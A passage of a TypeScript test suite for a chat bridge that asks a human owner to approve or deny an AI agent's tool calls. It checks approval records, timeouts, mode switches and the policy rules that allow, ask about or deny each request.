    { why: 'policy', rule: 'protected-path' },
    'protected-path',
  ],
  [
    'the owner replies in the thread',
    'Bash',
    (play) => play.send(reply('m-2', 'use the other file')),
    'superseded',
    { why: 'answered', text: 'use the other file' },
  ],
  [
    'the owner switches to automatic and the policy allows',
    'Bash',
    (play) => play.send(setMode('auto')),
    'allowed',
    'allow',
    'command-auto',
  ],
  [
    'the owner switches to automatic and the policy refuses',
    'Fickle',
    (play) => play.send(setMode('auto')),
    'denied',
    { why: 'policy', rule: 'edit-outside' },
    'edit-outside',
  ],
  ['the owner stops the task', 'Bash', (play) => play.send(stop('owner')), 'cancelled', { why: 'cancelled' }],
  ['the bridge shuts down', 'Bash', (play) => play.send(stop('shutdown')), 'cancelled', { why: 'cancelled' }],
  ['the thread is gone', 'Bash', (play) => play.send(threadGone), 'cancelled', { why: 'cancelled' }],
  [
    'the driver says the call no longer waits',
    'Bash',
    (play) => play.send({ type: 'permission_void', callId: openApproval(play).callId }),
    'cancelled',
    { why: 'cancelled' },
  ],
  [
    'nobody decides in time',
    'Bash',
    (play) => {
      play.pass(LIMITS.approvalTtlMs);
      return play.send(fire(`expire:${approvalId(play)}`));
    },
    'expired',
    { why: 'expired' },
  ],
  ['the turn ends', 'Bash', (play) => play.send(completed), 'cancelled', { why: 'cancelled' }],
  ['the agent dies', 'Bash', (play) => play.send(fatal(true)), 'cancelled', { why: 'cancelled' }],
  ['the agent has ended', 'Bash', (play) => play.send(ended), 'cancelled', { why: 'cancelled' }],
  [
    'the card cannot be posted',
    'Bash',
    (play) => play.send({ type: 'post_failed', slot: { approval: approvalId(play) } }),
    'cancelled',
    { why: 'not_shown' },
  ],
];

/** Every rule of the policy by name: a rule added to the policy has to be added here. */
const POLICY_RULES: Readonly<Record<PolicyRule, true>> = {
  'path-unresolvable': true,
  'protected-path': true,
  'escalation-unavailable': true,
  escalation: true,
  unclassified: true,
  'network-allowlisted': true,
  network: true,
  'read-unknown-paths': true,
  'read-in-cwd': true,
  'read-outside': true,
  'edit-unknown-paths': true,
  'edit-outside': true,
  'edit-execution-path': true,
  edit: true,
  'edit-auto': true,
  'command-unknown': true,
  'command-read-only': true,
  command: true,
  'command-auto': true,
};

describe('deciding an approval', () => {
  it('stores the decided record, answers the agent, stops its timers and replaces its card, in that order', () => {
    const play = waiting();
    const open = openApproval(play);
    const id = open.record.id;
    play.pass(MINUTE);
    const effects = play.send(click(id, 'deny'));
    assert.deepEqual(effects.slice(0, 6), [
      { type: 'put_approval', record: { ...open.record, state: 'denied', resolvedAt: play.now } },
      {
        type: 'permit',
        callId: open.callId,
        decision: { allow: false, message: denyMessage({ why: 'denied' }) },
      },
      {
        type: 'log',
        level: 'info',
        message: 'permit',
        fields: {
          callId: open.callId,
          tool: 'Bash',
          kind: 'command',
          answer: 'deny',
          approvalId: id,
          state: 'denied',
        },
      },
      { type: 'timer', name: `remind:${id}`, ms: null },
      { type: 'timer', name: `expire:${id}`, ms: null },
      { type: 'approval_outcome', refs: [ref(CARD_TS)], state: 'denied', summary: 'Bash summary' },
    ]);
    assert.deepEqual(play.state.approvals, []);
    assert.deepEqual(play.state.decidedEarly, []);
  });

  for (const [what, tool, decide, state, answer, rule] of WAYS) {
    const named = rule === undefined ? 'names no rule' : `names the rule ${rule}`;
    it(`${what}: the record is ${state} and ${named}, and the agent is answered once, in the words for it`, () => {
      const play = waiting({}, tool);
      const open = openApproval(play);
      const effects = decide(play);
      const stored = only(of(effects, 'put_approval'), 'record stored');
      assert.deepEqual(stored.record, {
        ...open.record,
        state,
        resolvedAt: play.now,
        ...(rule === undefined ? {} : { rule }),
      });
      const permit = permitOf(effects);
      assert.equal(permit.callId, open.callId);
      if (answer === 'allow') {
        assert.deepEqual(permit.decision, { allow: true });
        assert.equal(permit.subjectHash, sha256(approvalSubject(open.request)));
      } else {
        assert.equal(denial(permit), denyMessage(answer));
        assert.equal(permit.subjectHash, undefined);
      }
      assert.ok(
        effects.indexOf(stored) < effects.indexOf(permit),
        'the record is stored before the agent hears',
      );
      assert.deepEqual(permitLog(effects).fields?.answer, answer === 'allow' ? 'allow' : 'deny');
      assert.deepEqual(permitLog(effects).fields?.approvalId, open.record.id);
      assert.deepEqual(play.state.approvals, []);
      assert.equal(play.state.turn?.waitingSince, undefined);
    });
  }

  it('names every way an approval can end', () => {
    const states: Record<Decided, true> = {
      approved: true,
      allowed: true,
      denied: true,
      superseded: true,
      expired: true,
      cancelled: true,
    };
    assert.deepEqual([...new Set(WAYS.map((way) => way[3]))].sort(), Object.keys(states).sort());
  });

  it('names no rule in the record that is not one short word, as every rule of the policy is', () => {
    for (const rule of ['Not A Rule', 'edit outside', '', 'x'.repeat(65)]) {
      const play = waiting();
      play.policy = () => untyped<Decision>({ verdict: 'deny', rule });
      const effects = play.send(click(approvalId(play), 'approve'));
      const stored = only(of(effects, 'put_approval'), 'record stored');
      assert.equal(stored.record.state, 'denied', rule);
      assert.equal('rule' in stored.record, false, rule);
    }
  });

  it('names every rule of the policy in the record of what that rule decided', () => {
    for (const rule of Object.keys(POLICY_RULES) as PolicyRule[]) {
      // The owner approves, and the policy refuses by this rule.
      const refused = waiting();
      refused.policy = () => ({ verdict: 'deny', rule });
      const denied = only(
        of(refused.send(click(approvalId(refused), 'approve')), 'put_approval'),
        'record stored',
      );
      assert.deepEqual([denied.record.state, denied.record.rule], ['denied', rule]);
      // The owner switches to automatic mode, and the policy allows by this rule.
      const switched = waiting();
      switched.policy = () => ({ verdict: 'allow', rule });
      const allowed = only(of(switched.send(setMode('auto')), 'put_approval'), 'record stored');
      assert.deepEqual([allowed.record.state, allowed.record.rule], ['allowed', rule]);
    }
  });

  it('goes on with the turn once no approval is open: the wait does not count against the limit', () => {
    const play = running();
    play.pass(10 * MINUTE);
    play.send(ask(requestOf('Bash')));
    play.send(posted(approvalId(play)));
    assert.equal(play.state.turn?.waitingSince, play.now);
    play.pass(30 * MINUTE);
    const effects = play.send(click(approvalId(play), 'approve'));
    assert.equal(words(effects), 'decide:approved start:turn activity start:tick');
    assert.equal(play.stage, 'running');
    const turn = play.state.turn;
    assert.ok(turn);
    assert.equal(turn.waitingSince, undefined);
    assert.equal(turn.uncountedMs, 30 * MINUTE);
    assert.equal(workedMs(turn, play.now), 10 * MINUTE);
    assert.deepEqual(of(effects, 'timer').slice(-2), [
      { type: 'timer', name: 'turn', ms: LIMITS.turnTimeoutMs - 10 * MINUTE },
      { type: 'timer', name: 'tick', ms: TICK_MS },
    ]);
  });

  it('stays in the wait while another approval is open', () => {
    const play = waiting();
    play.send(ask(requestOf('Edit')));
    const since = play.state.turn?.waitingSince;
    play.pass(MINUTE);
    const effects = play.send(click(approvalId(play), 'deny'));
    assert.equal(words(effects), 'decide:denied');
    assert.equal(play.stage, 'waiting_approval');
    assert.equal(play.state.approvals.length, 1);
    assert.equal(play.state.turn?.waitingSince, since);
    assert.equal(play.timers.has('turn'), false);
  });

  it('keeps the outcome of an approval whose card is not posted yet, for the moment it is', () => {
    const play = running();
    play.send(ask(requestOf('Bash')));
    const open = openApproval(play);
    const effects = play.send(click(open.record.id, 'deny', ref(OTHER_TS)));
    // The click came from a card, so that card is replaced; the place is still stored by `posted`.
    assert.equal(words(effects), 'decide:denied start:turn activity start:tick');
    assert.deepEqual(only(of(effects, 'approval_outcome'), 'outcome').refs, [ref(OTHER_TS)]);
    assert.deepEqual(play.state.decidedEarly, [
      {
        id: open.record.id,
        state: 'denied',
        record: { ...open.record, state: 'denied', resolvedAt: play.now },
      },
    ]);

    // Where the policy decided, the record that is kept names the rule, as the outcome does.
    const refused = running();
    refused.send(ask(requestOf('Fickle')));
    const fickle = openApproval(refused);
    refused.send(setMode('auto'));
    assert.deepEqual(refused.state.decidedEarly, [
      {
        id: fickle.record.id,
        state: 'denied',
        rule: 'edit-outside',
        record: { ...fickle.record, state: 'denied', resolvedAt: refused.now, rule: 'edit-outside' },
      },
    ]);
  });

  it('replaces the clicked message as well when it is not the recorded card', () => {
    const elsewhere = waiting();
    const outcome = only(
      of(elsewhere.send(click(approvalId(elsewhere), 'approve', ref(OTHER_TS))), 'approval_outcome'),
      'outcome',
    );
    assert.deepEqual(outcome.refs, [ref(CARD_TS), ref(OTHER_TS)]);

    const onTheCard = waiting();
    const same = only(
      of(onTheCard.send(click(approvalId(onTheCard), 'approve')), 'approval_outcome'),
      'outcome',
    );
    assert.deepEqual(same.refs, [ref(CARD_TS)]);

    const nowhere = waiting();
    const unknown = only(
      of(
        nowhere.send(click(approvalId(nowhere), 'approve', untyped<MessageRef>({ channel: 7 }))),
        'approval_outcome',
      ),
      'outcome',
    );
    assert.deepEqual(unknown.refs, [ref(CARD_TS)]);

    // The same timestamp in another conversation is another message.
    const abroad = waiting();
    const far = { channel: 'D0000000002', ts: CARD_TS };
    const both = only(
      of(abroad.send(click(approvalId(abroad), 'approve', far)), 'approval_outcome'),
      'outcome',
    );
    assert.deepEqual(both.refs, [ref(CARD_TS), far]);
  });

  it('answers the oldest request with the reply and the others with the word that the owner answered', () => {
    const play = waiting();
    play.send(ask(requestOf('Edit')));
    play.send(ask(requestOf('WebFetch')));
    const [oldest, second, third] = play.state.approvals;
    assert.ok(oldest && second && third);
    const effects = play.send(reply('m-2', 'not like this'));
    assert.equal(
      words(effects),
      'decide:superseded decide:superseded:unposted decide:superseded:unposted start:turn activity start:tick',
    );
    const permits = of(effects, 'permit');
    assert.deepEqual(
      permits.map((permit) => [permit.callId, denial(permit)]),
      [
        [oldest.callId, denyMessage({ why: 'answered', text: 'not like this' })],
        [second.callId, denyMessage({ why: 'answered_elsewhere' })],
        [third.callId, denyMessage({ why: 'answered_elsewhere' })],
      ],
    );
    // The reply answered the requests. It is not sent to the agent as a message of its own.
    assert.deepEqual(of(effects, 'agent_send'), []);
    assert.deepEqual(play.state.record.waiting, []);
    assert.equal(play.stage, 'running');
  });
});

// ----------------------------------------------------------------------------- permission requests

/** What becomes of a request, by the example state it arrives in: it is judged only while a turn is in progress. */
const WHERE_JUDGED: Readonly<Record<Example, 'judged' | 'no_turn' | 'cancelled'>> = {
  dormant: 'no_turn',
  queued: 'no_turn',
  opening: 'no_turn',
  running: 'judged',
  waiting: 'judged',
  idle: 'no_turn',
  closing: 'cancelled',
  stopping: 'cancelled',
  failed: 'no_turn',
};

/**
 * The decision table of a request that arrives during a turn: the tool (its verdicts are in
 * `VERDICTS`; `Unknown` makes the judge throw), the mode of the record, whether automatic mode is
 * available on the machine; then the mode the judge is asked under, what becomes of the request,
 * and the rule that is logged.
 */
const REQUESTS: readonly [
  tool: string,
  mode: Mode,
  autoAvailable: boolean,
  judgedUnder: Mode,
  outcome: 'allow' | 'ask' | 'deny',
  rule: PolicyRule,
][] = [
  ['Read', 'ask', true, 'ask', 'allow', 'read-in-cwd'],
  ['Read', 'auto', true, 'auto', 'allow', 'read-in-cwd'],
  ['Read', 'ask', false, 'ask', 'allow', 'read-in-cwd'],
  ['Read', 'auto', false, 'ask', 'allow', 'read-in-cwd'],
  ['Edit', 'ask', true, 'ask', 'ask', 'edit'],
  ['Edit', 'auto', true, 'auto', 'allow', 'edit-auto'],
  ['Edit', 'ask', false, 'ask', 'ask', 'edit'],
  ['Edit', 'auto', false, 'ask', 'ask', 'edit'],
  ['Bash', 'ask', true, 'ask', 'ask', 'command'],
  ['Bash', 'auto', true, 'auto', 'allow', 'command-auto'],
  ['Bash', 'ask', false, 'ask', 'ask', 'command'],
  ['Bash', 'auto', false, 'ask', 'ask', 'command'],
  ['WebFetch', 'ask', true, 'ask', 'ask', 'network'],
  ['WebFetch', 'auto', true, 'auto', 'ask', 'network'],
  ['WebFetch', 'auto', false, 'ask', 'ask', 'network'],
  ['Secret', 'ask', true, 'ask', 'deny', 'protected-path'],
  ['Secret', 'auto', true, 'auto', 'deny', 'protected-path'],
  ['Secret', 'auto', false, 'ask', 'deny', 'protected-path'],
  ['Escape', 'ask', true, 'ask', 'deny', 'escalation-unavailable'],
  ['Escape', 'auto', true, 'auto', 'deny', 'escalation-unavailable'],
  ['Lost', 'ask', true, 'ask', 'deny', 'path-unresolvable'],
  ['Lost', 'auto', true, 'auto', 'deny', 'path-unresolvable'],
  ['Fickle', 'ask', true, 'ask', 'ask', 'edit'],
  ['Fickle', 'auto', true, 'auto', 'deny', 'edit-outside'],
  ['Fickle', 'auto', false, 'ask', 'ask', 'edit'],
  ['Unknown', 'ask', true, 'ask', 'deny', 'path-unresolvable'],
  ['Unknown', 'auto', true, 'auto', 'deny', 'path-unresolvable'],
  ['Unknown', 'auto', false, 'ask', 'deny', 'path-unresolvable'],
];

/** The rules whose denial is also told to the owner. */
const TOLD: readonly PolicyRule[] = ['protected-path', 'escalation-unavailable'];

describe('a permission request', () => {
  it('is judged only while a turn is in progress: elsewhere it is denied and neither the policy nor the owner is asked', () => {
    for (const example of EXAMPLE_NAMES) {
      const play = EXAMPLES[example]();
      const judgedBefore = play.judged.length;
      const before = play.state;
      const input = ask(requestOf('Read'));
      const effects = play.send(input);
      const permit = permitOf(effects);
      assert.equal(permit.callId, input.callId, example);
      const where = WHERE_JUDGED[example];
      if (where === 'judged') {
        assert.deepEqual(permit.decision, { allow: true }, example);
        assert.equal(play.judged.length, judgedBefore + 1, example);
        continue;
      }
      assert.equal(denial(permit), denyMessage({ why: where }), example);
      assert.equal(words(effects), 'permit:deny log:info', example);
      assert.deepEqual(permitLog(effects).fields, {
        callId: input.callId,
        tool: 'Read',
        kind: 'read',
        answer: 'deny',
        reason: where,
      });
      assert.equal(play.judged.length, judgedBefore, example);
      assert.equal(play.state, before, `${example}: nothing changes`);
    }
  });

  for (const [tool, mode, autoAvailable, judgedUnder, outcome, rule] of REQUESTS) {
    const machine = autoAvailable ? 'automatic mode available' : 'no automatic mode';
    it(`${tool} in mode ${mode}, ${machine}: judged under ${judgedUnder}, ${outcome} (${rule})`, () => {
      // `WebFetch` is asked about under both modes, so a request is open in the second state whatever the mode.
      for (const build of [running, (setup: Setup) => waiting(setup, 'WebFetch')]) {
        const play = build({ record: { mode }, autoAvailable });
        const judgedBefore = play.judged.length;
        const openBefore = play.state.approvals.length;
        const request = requestOf(tool);
        const input = ask(request);
        const effects = play.send(input);

        assert.deepEqual(
          play.judged.slice(judgedBefore).map((judgement) => [judgement.mode, judgement.request]),
          [[judgedUnder, request]],
        );
        if (outcome === 'ask') {
          // Nobody has answered: the owner is asked, and the request waits for it.
          assert.deepEqual(of(effects, 'permit'), []);
          assert.equal(play.state.approvals.length, openBefore + 1);
          const open = openApproval(play, openBefore);
          const offers: ApprovalChoice[] =
            judgedUnder === 'ask' && autoAvailable
              ? ['approve', 'deny', 'approve_auto']
              : ['approve', 'deny'];
          assert.deepEqual(open, {
            callId: input.callId,
            request,
            record: {
              id: open.record.id,
              sessionId: SESSION,
              requestId: request.id,
              subjectHash: sha256(approvalSubject(request)),
              summary: `${tool} summary`,
              offers,
              state: 'pending',
              createdAt: play.now,
            },
          });
          assert.match(open.record.id, new RegExp(`^${APPROVAL_ID_PREFIX}-\\d+$`));
          assert.deepEqual(effects.slice(0, 2), [
            { type: 'put_approval', record: open.record },
            {
              type: 'say',
              what: { kind: 'approval', approvalId: open.record.id },
              durable: false,
              mention: true,
              slot: { approval: open.record.id },
            },
          ]);
          assert.equal(play.stage, 'waiting_approval');
          continue;
        }

        const permit = permitOf(effects);
        assert.equal(permit.callId, input.callId);
        assert.equal(permit.subjectHash, undefined);
        assert.equal(play.state.approvals.length, openBefore);
        assert.deepEqual(of(effects, 'put_approval'), []);
        assert.deepEqual(permitLog(effects).fields, {
          callId: input.callId,
          tool,
          kind: request.kind,
          answer: outcome,
          rule,
        });
        if (outcome === 'allow') {
          assert.deepEqual(permit.decision, { allow: true });
          assert.equal(words(effects), 'permit:allow log:info');
        } else {
          assert.equal(denial(permit), denyMessage({ why: 'policy', rule }));
          const told = TOLD.includes(rule);
          assert.equal(
            words(effects),
            told ? 'permit:deny log:info say:policy_denied' : 'permit:deny log:info',
          );
          if (told) {
            assert.deepEqual(sayOf(effects, 'policy_denied'), {
              type: 'say',
              what: { kind: 'policy_denied', rule, tool },
              durable: false,
              mention: false,
            });
          }
        }
      }
    });
  }

  it('is denied on a verdict that is none of the three, and never allowed or asked for it', () => {
    const garbage: unknown[] = [
      undefined,
      null,
      'allow',
      {},
      { verdict: 'perhaps', rule: 'edit' },
      { verdict: 'ALLOW', rule: 'edit' },
      { verdict: true, rule: 'edit' },
      { verdict: ['allow'], rule: 'edit' },
    ];
    for (const answer of garbage) {
      const play = running();
      play.policy = () => untyped<Decision>(answer);
      const effects = play.send(ask(requestOf('Bash')));
      assert.equal(words(effects), 'permit:deny log:info', JSON.stringify(answer));
      assert.equal(play.stage, 'running');
    }
  });

  it('takes the rule of a verdict that names none for the rule of a request that could not be judged', () => {
    const unruly: unknown[] = [
      { verdict: 'deny' },
      { verdict: 'deny', rule: 7 },
      { verdict: 'deny', rule: null },
      { verdict: 'perhaps', rule: ['protected-path'] },
      'deny',
    ];
    for (const answer of unruly) {
      const play = running();
      play.policy = () => untyped<Decision>(answer);
      const effects = play.send(ask(requestOf('Bash')));
      const label = JSON.stringify(answer);
      assert.equal(
        denial(permitOf(effects)),
        denyMessage({ why: 'policy', rule: 'path-unresolvable' }),
        label,
      );
      assert.equal(permitLog(effects).fields?.rule, 'path-unresolvable', label);
    }
    // A rule that is named is the one that is told and logged, also with a verdict that is none.
    const named = running();
    named.policy = () => untyped<Decision>({ verdict: 'perhaps', rule: 'edit-outside' });
    const effects = named.send(ask(requestOf('Bash')));
    assert.equal(denial(permitOf(effects)), denyMessage({ why: 'policy', rule: 'edit-outside' }));
    assert.equal(permitLog(effects).fields?.rule, 'edit-outside');
  });

  it('tells the owner of a denial once per turn and rule', () => {
    const play = running();
    const told = (effects: SessionEffect[]): string[] =>
      of(effects, 'say').map((effect) =>
        effect.what.kind === 'policy_denied' ? effect.what.rule : effect.what.kind,
      );
    assert.deepEqual(told(play.send(ask(requestOf('Secret')))), ['protected-path']);
    assert.deepEqual(told(play.send(ask(requestOf('Secret')))), []);
    assert.deepEqual(told(play.send(ask(requestOf('Escape')))), ['escalation-unavailable']);
    assert.deepEqual(told(play.send(ask(requestOf('Escape')))), []);
    assert.deepEqual(told(play.send(ask(requestOf('Lost')))), []);
    // Every one of them was denied all the same.
    assert.equal(of(play.effects, 'permit').filter((permit) => !permit.decision.allow).length, 5);
    // The next turn tells again.
    play.play(text('done'), turnEnd('completed', { more: true }));
    assert.deepEqual(told(play.send(ask(requestOf('Secret')))), ['protected-path']);
  });

  it('begins the wait with the first open approval and not again with the second', () => {
    const play = running();
    play.pass(5 * MINUTE);
    const first = play.send(ask(requestOf('Bash')));
    assert.equal(words(first), 'put:pending say:approval stop:turn activity');
    assert.equal(play.state.turn?.waitingSince, play.now);
    const since = play.now;
    play.pass(MINUTE);
    const second = play.send(ask(requestOf('Edit')));
    assert.equal(words(second), 'put:pending say:approval');
    assert.equal(play.state.turn?.waitingSince, since);
    assert.deepEqual(
      play.state.approvals.map((open) => open.postedAt),
      [undefined, undefined],
    );
  });

  it('denies a request whose approval could get no id of its own, and one it cannot record', () => {
    const play = running();
    const ctx = { ...play.ctx(), newId: () => '' };
    const input = ask(requestOf('Bash'));
    const noId = reduce(play.state, input, ctx);
    assert.equal(words(noId.effects), 'permit:deny log:info');
    assert.equal(denial(permitOf(noId.effects)), denyMessage({ why: 'not_shown' }));
    assert.equal(noId.state, play.state);

    const twice = waiting();
    const taken = approvalId(twice);
    const sameId = reduce(twice.state, ask(requestOf('Edit')), { ...twice.ctx(), newId: () => taken });
    assert.equal(words(sameId.effects), 'permit:deny log:info');
    assert.equal(sameId.state.approvals.length, 1);
  });
});

// ----------------------------------------------------------------------------- a click on an approval

/**
 * The decision table of a click: the choice, whether the card offers it, what the policy says
 * when the request is judged again (`-`: it is not judged); then how the approval ends (`open`:
 * the click does not count) and the mode of the session afterwards.
 */
const CLICKS: readonly [
  choice: ApprovalChoice,
  offered: boolean,
  verdictNow: 'allow' | 'ask' | 'deny' | 'throws' | 'garbage' | '-',
  ends: Decided | 'open',
  modeAfter: Mode,
][] = [
  ['deny', true, '-', 'denied', 'ask'],
  ['approve', true, 'ask', 'approved', 'ask'],
  ['approve', true, 'allow', 'approved', 'ask'],
  ['approve', true, 'deny', 'denied', 'ask'],
  ['approve', true, 'throws', 'denied', 'ask'],
  ['approve', true, 'garbage', 'denied', 'ask'],
  ['approve_auto', true, 'ask', 'approved', 'auto'],
  ['approve_auto', true, 'allow', 'approved', 'auto'],
  ['approve_auto', true, 'deny', 'denied', 'auto'],
  ['approve_auto', true, 'throws', 'denied', 'auto'],
  ['approve_auto', false, '-', 'open', 'ask'],
];

describe('a click on an approval', () => {
  for (const [choice, offered, verdictNow, ends, modeAfter] of CLICKS) {
    const offer = offered ? 'offered' : 'not offered';
    it(`${choice}, ${offer}, the policy now says ${verdictNow}: ${ends}, mode ${modeAfter}`, () => {
      // An escalation is never offered together with the switch to automatic mode.
      const play = running();
      const request = requestOf('WebFetch', { escalation: !offered });
      play.send(ask(request));
      const open = openApproval(play);
      play.send(posted(open.record.id));
      assert.equal(open.record.offers.includes(choice), offered);
      play.policy = (): Decision => {
        if (verdictNow === 'throws') throw new Error('the policy cannot judge');
        if (verdictNow === 'garbage') return untyped<Decision>({ verdict: 'fine', rule: 'network' });
        return { verdict: verdictNow === '-' ? 'deny' : verdictNow, rule: 'network' };
      };
      const judgedBefore = play.judged.length;
      const stateBefore = play.state;
      const effects = play.send(click(open.record.id, choice));

      if (ends === 'open') {
        // Only the time of the owner's last input changes.
        assert.deepEqual(effects, []);
        assert.deepEqual(play.state, {
          ...stateBefore,
          record: { ...stateBefore.record, activeAt: play.now },
        });
        assert.equal(play.judged.length, judgedBefore);
        return;
      }
      const judgedNow = play.judged.slice(judgedBefore);
      if (verdictNow === '-') assert.deepEqual(judgedNow, []);
      else
        assert.deepEqual(judgedNow[0], {
          mode: 'ask',
          request,
          verdict: verdictNow === 'throws' ? 'threw' : verdictNow,
        });

      const stored = only(of(effects, 'put_approval'), 'record stored');
      assert.equal(stored.record.state, ends);
      const permit = permitOf(effects);
      const outcome = only(of(effects, 'approval_outcome'), 'outcome');
      assert.equal(permit.callId, open.callId);
      if (ends === 'approved') {
        assert.deepEqual(permit.decision, { allow: true });
        assert.equal(permit.subjectHash, sha256(approvalSubject(request)));
        assert.equal(outcome.rule, undefined);
        // The owner decided: the record names no rule, whatever rule the policy agreed by.
        assert.equal('rule' in stored.record, false);
        assert.deepEqual(of(effects, 'say'), []);
      } else if (verdictNow === '-') {
        assert.equal(denial(permit), denyMessage({ why: 'denied' }));
        assert.equal(outcome.rule, undefined);
        assert.equal('rule' in stored.record, false);
        assert.deepEqual(of(effects, 'say'), []);
      } else {
        // The owner approved and the policy refused: the agent and the owner are told that, and
        // the record names the rule.
        const rule: PolicyRule = verdictNow === 'throws' ? 'path-unresolvable' : 'network';
        assert.equal(denial(permit), denyMessage({ why: 'policy', rule }));
        assert.equal(outcome.rule, rule);
        assert.equal(stored.record.rule, rule);
        assert.deepEqual(of(effects, 'say'), [
          {
            type: 'say',
            what: { kind: 'policy_denied', rule, tool: 'WebFetch' },
            durable: false,
            mention: false,
          },
        ]);
      }
      assert.equal(play.state.record.mode, modeAfter);
      assert.equal(play.stage, 'running');
      assert.deepEqual(
        of(effects, 'agent_set_mode'),
        modeAfter === 'auto' ? [{ type: 'agent_set_mode', mode: 'auto' }] : [],
      );
    });
  }

  it('counts only for an approval that is open, and only once', () => {
    const play = waiting();
    const id = approvalId(play);
    assert.deepEqual(play.send(click('apr-unknown', 'approve')), []);
    assert.deepEqual(play.send(click(id, untyped<ApprovalChoice>('constructor'))), []);
    assert.deepEqual(play.send(click(id, untyped<ApprovalChoice>(undefined))), []);
    assert.equal(play.state.approvals.length, 1);
    assert.equal(words(play.send(click(id, 'approve'))), 'decide:approved start:turn activity start:tick');
    assert.deepEqual(play.send(click(id, 'approve')), []);
    assert.deepEqual(play.send(click(id, 'deny')), []);
    assert.equal(of(play.effects, 'permit').length, 1);
  });

  it('judges under ask on a machine without automatic mode, whatever the record says', () => {
    const play = waiting({ record: { mode: 'auto' }, autoAvailable: false });
    const before = play.judged.length;
    play.send(click(approvalId(play), 'approve'));
    assert.deepEqual(
      play.judged.slice(before).map((judgement) => judgement.mode),
      ['ask'],
    );
  });
});

// ----------------------------------------------------------------------------- the mode

/**
 * The decision table of `set_mode`: the mode of the record, the mode asked for, whether automatic
 * mode is available and whether the switch is announced; then what is said and the mode afterwards.
 * The control card is redrawn in every row, also where the mode stays as it is.
 */
const SWITCHES: readonly [
  from: Mode,
  to: Mode,
  autoAvailable: boolean,
  announce: boolean,
  said: Saying['kind'] | '-',
  after: Mode,
][] = [
  ['ask', 'auto', true, true, 'mode_changed', 'auto'],
  ['ask', 'auto', true, false, '-', 'auto'],
  ['ask', 'auto', false, true, 'auto_unavailable', 'ask'],
  ['ask', 'auto', false, false, 'auto_unavailable', 'ask'],
  ['auto', 'auto', true, true, 'mode_is', 'auto'],
  ['auto', 'auto', true, false, '-', 'auto'],
  ['auto', 'auto', false, true, 'auto_unavailable', 'auto'],
  ['ask', 'ask', true, true, 'mode_is', 'ask'],
  ['ask', 'ask', false, false, '-', 'ask'],
  ['auto', 'ask', true, true, 'mode_changed', 'ask'],
  ['auto', 'ask', true, false, '-', 'ask'],
  ['auto', 'ask', false, true, 'mode_changed', 'ask'],
];

describe('set_mode', () => {
  for (const [from, to, autoAvailable, announce, saidKind, after] of SWITCHES) {
    const machine = autoAvailable ? 'automatic mode available' : 'no automatic mode';
    const loud = announce ? 'announced' : 'silent';
    it(`${from} to ${to}, ${machine}, ${loud}: says ${saidKind}, mode ${after}`, () => {
      const play = running({ record: { mode: from }, autoAvailable });
      const effects = play.send(setMode(to, announce));
      assert.deepEqual(
        of(effects, 'say').map((effect) => effect.what.kind),
        saidKind === '-' ? [] : [saidKind],
      );
      for (const effect of of(effects, 'say'))
        assert.deepEqual([effect.durable, effect.mention], [false, false]);
      assert.equal(play.state.record.mode, after);
      const switched = from !== after;
      // A mode that stays as it is changes nothing for the agent or the activity message. The
      // control card is redrawn all the same, in front of what is said.
      assert.equal(
        words(effects.filter((effect) => effect.type !== 'say')),
        switched ? 'agent_set_mode redraw_control activity' : 'redraw_control',
      );
      if (switched)
        assert.deepEqual(of(effects, 'agent_set_mode'), [{ type: 'agent_set_mode', mode: after }]);
      else assert.deepEqual(effects[0], { type: 'redraw_control' });
      assert.deepEqual(play.state.controlDrawn, { mode: after });
    });
  }

  it('does nothing for what is no mode', () => {
    const play = running();
    for (const mode of ['AUTO', '', undefined, null, 1]) {
      assert.deepEqual(play.send(setMode(untyped<Mode>(mode), true)), []);
    }
    assert.equal(play.state.record.mode, 'ask');
  });

  it('judges every open approval again on a switch to automatic, and none on a switch back', () => {
    const play = running();
    play.play(
      ask(requestOf('Bash')),
      ask(requestOf('WebFetch')),
      ask(requestOf('Fickle')),
      ask(requestOf('Unknown')),
    );
    // `Unknown` is denied at once: the judge throws for it. Three requests are open.
    assert.equal(play.state.approvals.length, 3);
    const [bash, web, fickle] = play.state.approvals;
    assert.ok(bash && web && fickle);
    const before = play.judged.length;
    const effects = play.send(setMode('auto', true));
    assert.equal(
      words(effects),
      'agent_set_mode redraw_control activity decide:allowed:unposted decide:denied:unposted say:mode_changed',
    );
    assert.deepEqual(
      play.judged.slice(before).map((judgement) => [judgement.mode, judgement.request, judgement.verdict]),
      [
        ['auto', bash.request, 'allow'],
        ['auto', web.request, 'ask'],
        ['auto', fickle.request, 'deny'],
      ],
    );
    assert.deepEqual(
      of(effects, 'permit').map((permit) => [permit.callId, permit.decision.allow, permit.subjectHash]),
      [
        [bash.callId, true, sha256(approvalSubject(bash.request))],
        [fickle.callId, false, undefined],
      ],
    );
    assert.equal(
      denial(of(effects, 'permit')[1] as Permit),
      denyMessage({ why: 'policy', rule: 'edit-outside' }),
    );
    assert.deepEqual(
      play.state.decidedEarly.map((early) => [early.id, early.state, early.rule]),
      [
        [bash.record.id, 'allowed', 'command-auto'],
        [fickle.record.id, 'denied', 'edit-outside'],
      ],
    );
    // The policy decided both: each record names the rule that did.
    assert.deepEqual(
      of(effects, 'put_approval').map((stored) => [
        stored.record.id,
        stored.record.state,
        stored.record.rule,
      ]),
      [
        [bash.record.id, 'allowed', 'command-auto'],
        [fickle.record.id, 'denied', 'edit-outside'],
      ],
    );
    // The one the policy still asks about stays open, and the wait goes on.
    assert.deepEqual(
      play.state.approvals.map((open) => open.callId),
      [web.callId],
    );
    assert.equal(play.stage, 'waiting_approval');

    const again = play.judged.length;
    assert.equal(
      words(play.send(setMode('ask', true))),
      'agent_set_mode redraw_control activity say:mode_changed',
    );
    assert.equal(play.judged.length, again);
    assert.equal(play.state.approvals.length, 1);
  });

  it('denies an approval the policy cannot judge under automatic mode', () => {
    const play = waiting();
    play.policy = () => {
      throw new Error('the policy cannot judge');
    };
    const effects = play.send(setMode('auto'));
    assert.equal(
      words(effects),
      'agent_set_mode redraw_control activity decide:denied start:turn activity start:tick',
    );
    assert.equal(denial(permitOf(effects)), denyMessage({ why: 'policy', rule: 'path-unresolvable' }));
    assert.equal(only(of(effects, 'approval_outcome'), 'outcome').rule, 'path-unresolvable');
    assert.equal(only(of(effects, 'put_approval'), 'record stored').record.rule, 'path-unresolvable');
  });

  it('tells the agent only while it is open, and redraws only what is shown', () => {
    const expected: Record<Example, string> = {
      dormant: '-',
      queued: 'redraw_control activity',
      opening: 'redraw_control activity',
      running: 'agent_set_mode redraw_control activity',
      waiting: 'agent_set_mode redraw_control activity',
      idle: 'agent_set_mode redraw_control',
      closing: 'redraw_control',
      stopping: 'redraw_control activity',
